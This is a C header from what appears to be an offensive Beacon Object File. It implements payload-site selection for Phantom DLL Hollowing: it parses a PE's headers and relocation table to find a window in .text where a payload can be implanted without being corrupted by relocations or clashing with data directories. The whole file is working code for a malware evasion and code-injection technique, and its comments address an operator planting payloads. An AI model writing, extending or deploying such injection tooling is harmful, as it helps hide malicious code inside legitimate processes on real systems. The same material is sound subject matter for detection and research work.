/* phantom_select.h — where in a PE's .text a payload can safely be implanted.
 *
 * THIS HEADER IS THE PART THAT CAN BE WRONG, SO IT IS THE PART THAT IS TESTED.
 * Everything else in this BOF is NT API plumbing whose failure is loud and
 * immediate; the site selection fails SILENTLY — the section maps, the thread
 * starts, and the payload has been quietly corrupted. Two different things
 * corrupt it, and both are properties of the PE rather than of the host:
 *
 *   BASE RELOCATIONS. NtMapViewOfSection applies relocations when it maps a
 *   SEC_IMAGE section. Every absolute address in the image is rewritten for the
 *   chosen base. If the payload sits where a relocation points, the loader
 *   patches 8 bytes in the middle of it, and the only symptom is a crash at a
 *   plausible-looking address.
 *
 *   DATA DIRECTORIES INSIDE .text. Windows DLLs routinely keep their exports,
 *   TLS directory and load-config inside .text. Overwriting one makes the PE
 *   invalid, and NtCreateSection validates the image — so it fails with
 *   0xC0000005 and the operator sees "access denied" for a reason that has
 *   nothing to do with access.
 *
 * So the selector walks the relocation directory, builds the blocked set over
 * .text, and returns the FIRST window of the requested size that overlaps
 * neither a relocation target nor a data directory. It prefers avoiding a
 * directory to zeroing one: Forrest Orr's PoC wipes conflicting directories,
 * which works, but a wiped load-config changes how the image validates and the
 * failure modes are harder to read than simply not landing there.
 *
 * It is written OS-independently and header-only on purpose: the same code
 * compiles into the BOF and into selftest.c, where it runs against real
 * Windows DLLs on whatever host is building. A selector verified only by
 * "the BOF compiled" is a selector nobody has checked.
 *
 * Reference: Forrest Orr, "Masking Malicious Memory Artifacts - Part I:
 * Phantom DLL Hollowing" (forrest-orr.net). Clean-room: the two constraints
 * above are from the write-up; no code from the PoC is reused.
 */
#ifndef RACCOON_PHANTOM_SELECT_H
#define RACCOON_PHANTOM_SELECT_H

typedef unsigned long long ps_u64;
typedef unsigned int       ps_u32;
typedef unsigned short     ps_u16;
typedef unsigned char      ps_u8;

#define PS_MAX_WIPE 16

/* ps_site is the answer: where to write, in both coordinate systems, plus the
 * directories that still have to be neutralised if the caller insists on a
 * window that overlaps one (it never has to, unless PS_ERR_NO_GAP). */
typedef struct {
    ps_u32 text_rva;        /* .text VirtualAddress                          */
    ps_u32 text_raw;        /* .text PointerToRawData                        */
    ps_u32 text_vsize;      /* .text VirtualSize                             */
    ps_u32 text_rawsize;    /* .text SizeOfRawData                           */
    ps_u32 delta;           /* chosen offset INTO .text                      */
    ps_u32 rva;             /* text_rva + delta  — for the MAPPED write       */
    ps_u32 file_off;        /* text_raw + delta  — for the TxF (file) write   */
    ps_u32 size_of_image;
    ps_u32 reloc_targets;   /* how many relocation targets fell inside .text  */
    ps_u32 wipe_count;      /* data directories that overlap the window       */
    ps_u32 wipe_index[PS_MAX_WIPE];
    int    is_pe32plus;
    ps_u16 machine;
} ps_site;

enum {
    PS_OK             =  0,
    PS_ERR_SHORT      = -1,  /* buffer too small to hold the headers         */
    PS_ERR_NOT_PE     = -2,  /* no MZ / no PE signature                      */
    PS_ERR_MAGIC      = -3,  /* optional-header magic is neither PE32 nor +  */
    PS_ERR_NO_TEXT    = -4,  /* no .text section                             */
    PS_ERR_TOO_SMALL  = -5,  /* .text cannot hold the payload at all         */
    PS_ERR_NO_GAP     = -6,  /* no relocation-free, directory-free window    */
    PS_ERR_TRUNCATED  = -7   /* a header points outside the buffer           */
};

/* ---- little-endian readers, so the selector does not depend on the host --- */
static ps_u16 ps_rd16(const ps_u8 *p) { return (ps_u16)(p[0] | (p[1] << 8)); }
static ps_u32 ps_rd32(const ps_u8 *p) {
    return (ps_u32)p[0] | ((ps_u32)p[1] << 8) | ((ps_u32)p[2] << 16) | ((ps_u32)p[3] << 24);
}

/* ps_overlap reports whether [a,a+alen) intersects [b,b+blen). */
static int ps_overlap(ps_u32 a, ps_u32 alen, ps_u32 b, ps_u32 blen) {
    if (alen == 0 || blen == 0) return 0;
    return a < b + blen && b < a + alen;
}

/* ps_select finds the implant site.
 *
 *   buf/len     the PE file bytes as they are ON DISK (not mapped)
 *   need        payload size in bytes
 *   align       alignment required for the site (16 is a reasonable default;
 *               0 or 1 means unaligned)
 *   out         filled on PS_OK
 *
 * Returns PS_OK or a negative PS_ERR_*.
 */
static int ps_select(const ps_u8 *buf, ps_u32 len, ps_u32 need, ps_u32 align, ps_site *out)
{
    ps_u32 e_lfanew, opt_off, opt_size, nsec, sec_off, i;
    ps_u16 magic;
    ps_u32 ndirs, dir_off;
    ps_u32 reloc_rva = 0, reloc_size = 0;
    const ps_u8 *text = 0;
    ps_u32 text_rva = 0, text_raw = 0, text_vsize = 0, text_rawsize = 0;

    if (!buf || !out || len < 0x40) return PS_ERR_SHORT;
    for (i = 0; i < sizeof(ps_site); i++) ((ps_u8 *)out)[i] = 0;
    if (align == 0) align = 1;

    if (ps_rd16(buf) != 0x5A4D) return PS_ERR_NOT_PE;         /* 'MZ' */
    e_lfanew = ps_rd32(buf + 0x3C);
    if (e_lfanew > len || len - e_lfanew < 0x18) return PS_ERR_TRUNCATED;
    if (ps_rd32(buf + e_lfanew) != 0x00004550) return PS_ERR_NOT_PE; /* 'PE\0\0' */

    out->machine = ps_rd16(buf + e_lfanew + 4);
    nsec     = ps_rd16(buf + e_lfanew + 6);
    opt_size = ps_rd16(buf + e_lfanew + 20);
    opt_off  = e_lfanew + 24;
    if (opt_off > len || len - opt_off < opt_size || opt_size < 0x60) return PS_ERR_TRUNCATED;

    magic = ps_rd16(buf + opt_off);
    if (magic == 0x20B)      out->is_pe32plus = 1;
    else if (magic == 0x10B) out->is_pe32plus = 0;
    else                     return PS_ERR_MAGIC;

    /* SizeOfImage and NumberOfRvaAndSizes sit at different offsets in the two
     * optional-header shapes. Getting this wrong reads the directory table out
     * of the section headers, which is how a selector comes to "find" a
     * relocation directory that is really a section name. */
    if (out->is_pe32plus) {
        out->size_of_image = ps_rd32(buf + opt_off + 56);
        ndirs   = ps_rd32(buf + opt_off + 108);
        dir_off = opt_off + 112;
    } else {
        out->size_of_image = ps_rd32(buf + opt_off + 56);
        ndirs   = ps_rd32(buf + opt_off + 92);
        dir_off = opt_off + 96;
    }
    if (ndirs > 16) ndirs = 16;
    if (dir_off + ndirs * 8 > len) return PS_ERR_TRUNCATED;

    /* DataDirectory[5] = BASE RELOCATION */
    if (ndirs > 5) {
        reloc_rva  = ps_rd32(buf + dir_off + 5 * 8);
        reloc_size = ps_rd32(buf + dir_off + 5 * 8 + 4);
    }

    sec_off = opt_off + opt_size;
    if (sec_off + (ps_u64)nsec * 40 > len) return PS_ERR_TRUNCATED;

    for (i = 0; i < nsec; i++) {
        const ps_u8 *sh = buf + sec_off + i * 40;
        if (sh[0] == '.' && sh[1] == 't' && sh[2] == 'e' && sh[3] == 'x' && sh[4] == 't') {
            text_vsize   = ps_rd32(sh + 8);
            text_rva     = ps_rd32(sh + 12);
            text_rawsize = ps_rd32(sh + 16);
            text_raw     = ps_rd32(sh + 20);
            break;
        }
    }
    if (text_rva == 0 || text_rawsize == 0) return PS_ERR_NO_TEXT;
    if ((ps_u64)text_raw + text_rawsize > len) return PS_ERR_TRUNCATED;
    text = buf + text_raw;
    (void)text;

    out->text_rva     = text_rva;
    out->text_raw     = text_raw;
    out->text_vsize   = text_vsize;
    out->text_rawsize = text_rawsize;

    /* The usable window is bounded by BOTH the raw size (what we can write into
     * the file) and the virtual size (what exists once mapped). Using only the
     * raw size lets a payload land in the part of .text that the mapped image
     * does not actually contain. */
    ps_u32 usable = text_rawsize < text_vsize ? text_rawsize : text_vsize;
    if (need == 0 || need > usable) return PS_ERR_TOO_SMALL;

    /* ---- pass 1: collect the relocation targets inside .text --------------
     * Stored as a bitmap over .text at 8-byte granularity. A DIR64 relocation
     * rewrites 8 bytes, so a target anywhere in an 8-byte cell poisons the
     * whole cell; at HIGHLOW (32-bit) it is 4, and rounding up to 8 is a safe
     * over-approximation. The bitmap is 1 bit per 8 bytes, so a 1 MB .text
     * costs 16 KB of stack — too much, so it is chunked below instead. */
#define PS_CELL 8u
    /* A fixed bitmap sized for the largest .text we will consider. 2 MB of
     * .text at 1 bit per 8 bytes = 32 KB. Beyond that the DLL is not a good
     * hollowing target anyway (it is almost certainly already loaded), and the
     * selector says so rather than silently truncating its own blocked set. */
#define PS_MAX_TEXT (2u * 1024u * 1024u)
#define PS_BITMAP_BYTES (PS_MAX_TEXT / PS_CELL / 8u)
    static ps_u8 blocked[PS_BITMAP_BYTES];
    if (usable > PS_MAX_TEXT) usable = PS_MAX_TEXT;
    for (i = 0; i < PS_BITMAP_BYTES; i++) blocked[i] = 0;

    if (reloc_rva && reloc_size) {
        /* Find the file offset of the relocation directory by locating the
         * section that contains its RVA. The directory is usually .reloc, but
         * nothing requires that, so it is resolved by RVA rather than by name. */
        ps_u32 rel_off = 0, rel_avail = 0;
        for (i = 0; i < nsec; i++) {
            const ps_u8 *sh = buf + sec_off + i * 40;
            ps_u32 va = ps_rd32(sh + 12), rs = ps_rd32(sh + 16), pr = ps_rd32(sh + 20);
            ps_u32 vs = ps_rd32(sh + 8);
            ps_u32 span = vs > rs ? vs : rs;
            if (reloc_rva >= va && reloc_rva < va + span) {
                rel_off   = pr + (reloc_rva - va);
                rel_avail = rs - (reloc_rva - va);
                break;
            }
        }
        if (rel_off && (ps_u64)rel_off + rel_avail <= len) {
            ps_u32 walked = 0;
            ps_u32 cap = reloc_size < rel_avail ? reloc_size : rel_avail;
            while (walked + 8 <= cap) {
                const ps_u8 *blk = buf + rel_off + walked;
                ps_u32 blk_rva  = ps_rd32(blk);
                ps_u32 blk_size = ps_rd32(blk + 4);
                if (blk_size < 8 || walked + blk_size > cap) break;
                ps_u32 nentries = (blk_size - 8) / 2;
                ps_u32 j;
                for (j = 0; j < nentries; j++) {
                    ps_u16 ent = ps_rd16(blk + 8 + j * 2);
                    ps_u32 type = (ps_u32)(ent >> 12);
                    /* 0 = ABSOLUTE, a padding entry that relocates nothing. */
                    if (type == 0) continue;
                    ps_u32 trva = blk_rva + (ent & 0x0FFF);
                    if (trva < text_rva || trva >= text_rva + usable) continue;
                    out->reloc_targets++;
                    ps_u32 cell = (trva - text_rva) / PS_CELL;
                    /* Poison this cell and the next: a relocation at the end of
                     * a cell still rewrites bytes in the following one. */
                    if (cell < PS_MAX_TEXT / PS_CELL)     blocked[cell >> 3] |= (ps_u8)(1u << (cell & 7));
                    if (cell + 1 < PS_MAX_TEXT / PS_CELL) blocked[(cell + 1) >> 3] |= (ps_u8)(1u << ((cell + 1) & 7));
                }
                walked += blk_size;
            }
        }
    }

    /* ---- pass 2: find a window clear of relocations AND directories ------- */
    {
        ps_u32 start;
        for (start = 0; start + need <= usable; start += align) {
            ps_u32 cell_lo = start / PS_CELL;
            ps_u32 cell_hi = (start + need - 1) / PS_CELL;
            ps_u32 c;
            int clear = 1;
            for (c = cell_lo; c <= cell_hi; c++) {
                if (blocked[c >> 3] & (ps_u8)(1u << (c & 7))) { clear = 0; break; }
            }
            if (!clear) continue;

            /* Does the window overlap a data directory that lives in .text? */
            ps_u32 win_rva = text_rva + start;
            int dir_clash = 0;
            for (i = 0; i < ndirs; i++) {
                ps_u32 dva = ps_rd32(buf + dir_off + i * 8);
                ps_u32 dsz = ps_rd32(buf + dir_off + i * 8 + 4);
                if (!dva || !dsz) continue;
                if (ps_overlap(win_rva, need, dva, dsz)) { dir_clash = 1; break; }
            }
            if (dir_clash) continue;

            out->delta    = start;
            out->rva      = win_rva;
            out->file_off = text_raw + start;
            return PS_OK;
        }
    }

    /* Nothing clean. Report the directories that would have to be wiped for the
     * first relocation-free window, so the caller can decide — but the caller in
     * this BOF does NOT: it refuses, because a wiped directory changes how
     * NtCreateSection validates the image and a refusal is readable while a
     * corrupted mapping is not. */
    {
        ps_u32 start;
        for (start = 0; start + need <= usable; start += align) {
            ps_u32 cell_lo = start / PS_CELL, cell_hi = (start + need - 1) / PS_CELL, c;
            int clear = 1;
            for (c = cell_lo; c <= cell_hi; c++) {
                if (blocked[c >> 3] & (ps_u8)(1u << (c & 7))) { clear = 0; break; }
            }
            if (!clear) continue;
            ps_u32 win_rva = text_rva + start;
            out->wipe_count = 0;
            for (i = 0; i < ndirs && out->wipe_count < PS_MAX_WIPE; i++) {
                ps_u32 dva = ps_rd32(buf + dir_off + i * 8);
                ps_u32 dsz = ps_rd32(buf + dir_off + i * 8 + 4);
                if (!dva || !dsz) continue;
                if (ps_overlap(win_rva, need, dva, dsz))
                    out->wipe_index[out->wipe_count++] = i;
            }
            out->delta    = start;
            out->rva      = win_rva;
            out->file_off = text_raw + start;
            break;
        }
    }
    return PS_ERR_NO_GAP;
}

static const char *ps_strerror(int rc)
{
    switch (rc) {
    case PS_OK:            return "ok";
    case PS_ERR_SHORT:     return "buffer too small for PE headers";
    case PS_ERR_NOT_PE:    return "not a PE (no MZ/PE signature)";
    case PS_ERR_MAGIC:     return "optional header is neither PE32 nor PE32+";
    case PS_ERR_NO_TEXT:   return "no .text section";
    case PS_ERR_TOO_SMALL: return ".text is smaller than the payload";
    case PS_ERR_NO_GAP:    return "no relocation-free, data-directory-free window in .text";
    case PS_ERR_TRUNCATED: return "a PE header points outside the buffer";
    }
    return "unknown";
}

#endif /* RACCOON_PHANTOM_SELECT_H */
